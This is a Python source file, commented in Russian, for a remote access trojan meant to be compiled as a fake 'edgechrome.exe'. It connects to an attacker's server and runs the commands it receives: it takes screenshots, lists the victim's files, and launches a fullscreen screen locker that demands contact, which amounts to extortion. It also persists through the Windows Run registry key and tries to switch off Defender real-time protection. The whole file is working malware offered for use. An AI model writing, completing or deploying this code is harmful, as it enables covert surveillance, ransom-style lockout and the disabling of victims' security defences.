# utils/ratnik_client.py – скрипт для компиляции в EXE (ратник)
# Это отдельный файл, который будет собираться в edgechrome.exe
import socket
import json
import os
import sys
import time
import threading
import subprocess
import winreg
import ctypes
import ctypes.wintypes
import base64
from PIL import ImageGrab
import io

# Конфигурация сервера
SERVER_HOST = "ваш_сервер_или_ip"  # Заменить на реальный IP/VPS
SERVER_PORT = 8888

def register_machine():
    machine_id = os.environ.get('COMPUTERNAME', 'unknown')
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((SERVER_HOST, SERVER_PORT))
        # Отправляем идентификацию
        msg = json.dumps({"machine_id": machine_id}) + "\n"
        s.send(msg.encode())
        # Ждём подтверждение
        data = s.recv(1024)
        resp = json.loads(data.decode())
        if resp.get('status') == 'ok':
            return s
        else:
            s.close()
            return None
    except Exception as e:
        return None

def main_loop(sock):
    # Основной цикл: читаем команды от сервера
    while True:
        try:
            data = sock.recv(1024)
            if not data:
                break
            cmd = json.loads(data.decode())
            command = cmd.get('cmd')
            if command:
                result = execute_command(command)
                response = json.dumps({"result": result}) + "\n"
                sock.send(response.encode())
        except:
            break

def execute_command(cmd):
    # Парсим команду
    parts = cmd.split()
    if parts[0] == "screenshot":
        # Делаем скриншот
        img = ImageGrab.grab()
        buffered = io.BytesIO()
        img.save(buffered, format="PNG")
        img_base64 = base64.b64encode(buffered.getvalue()).decode()
        return "data:image/png;base64," + img_base64
    elif parts[0] == "list_files":
        path = parts[1] if len(parts) > 1 else "C:\\"
        try:
            files = os.listdir(path)
            return "\n".join(files[:20])  # первые 20
        except Exception as e:
            return str(e)
    elif parts[0] == "winlocker":
        # Запускаем winlocker (отдельный поток)
        threading.Thread(target=winlocker, args=(parts[1], parts[2])).start()
        return "Winlocker started"
    elif parts[0] == "uninstall":
        # Удаляем себя и автозагрузку
        uninstall()
        return "Uninstalled"
    else:
        return "Unknown command"

def winlocker(username, platform):
    # Создаем черное окно на весь экран, блокируем клавиши
    # Используем tkinter
    import tkinter as tk
    root = tk.Tk()
    root.attributes('-fullscreen', True)
    root.configure(bg='black')
    root.overrideredirect(True)
    root.focus_force()
    # Блокируем Alt+F4
    root.bind('<Alt-F4>', lambda e: "break")
    root.bind('<Control-Alt-Delete>', lambda e: "break")
    # Метка
    label = tk.Label(root, text=f"Пишите мне в {platform}: {username}", fg='white', bg='black', font=('Arial', 30))
    label.pack(expand=True)
    root.mainloop()

def add_to_startup():
    # Добавляем в автозагрузку
    key = winreg.HKEY_CURRENT_USER
    subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as regkey:
            winreg.SetValueEx(regkey, "edgechrome", 0, winreg.REG_SZ, sys.argv[0])
    except:
        pass

def disable_defender():
    # Попытка отключить Defender через PowerShell
    try:
        subprocess.run('powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"', shell=True, capture_output=True)
    except:
        pass

def uninstall():
    # Удаляем из автозагрузки
    key = winreg.HKEY_CURRENT_USER
    subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as regkey:
            winreg.DeleteValue(regkey, "edgechrome")
    except:
        pass
    # Завершаем процесс и удаляем файл
    # (в реальности нужно остановить себя и удалить)
    os.remove(sys.argv[0])

if __name__ == "__main__":
    # Маскировка: проверяем, не запущен ли уже
    # Мьютекс
    import win32event, win32api, winerror
    mutex = win32event.CreateMutex(None, False, "Global\\edgechrome_mutex")
    if win32api.GetLastError() == winerror.ERROR_ALREADY_EXISTS:
        sys.exit()

    # Добавляем в автозагрузку
    add_to_startup()
    # Отключаем Defender
    disable_defender()
    # Подключаемся к серверу
    sock = register_machine()
    if sock:
        main_loop(sock)
    else:
        # Если не удалось подключиться, пробуем периодически
        while True:
            time.sleep(10)
            sock = register_machine()
            if sock:
                main_loop(sock)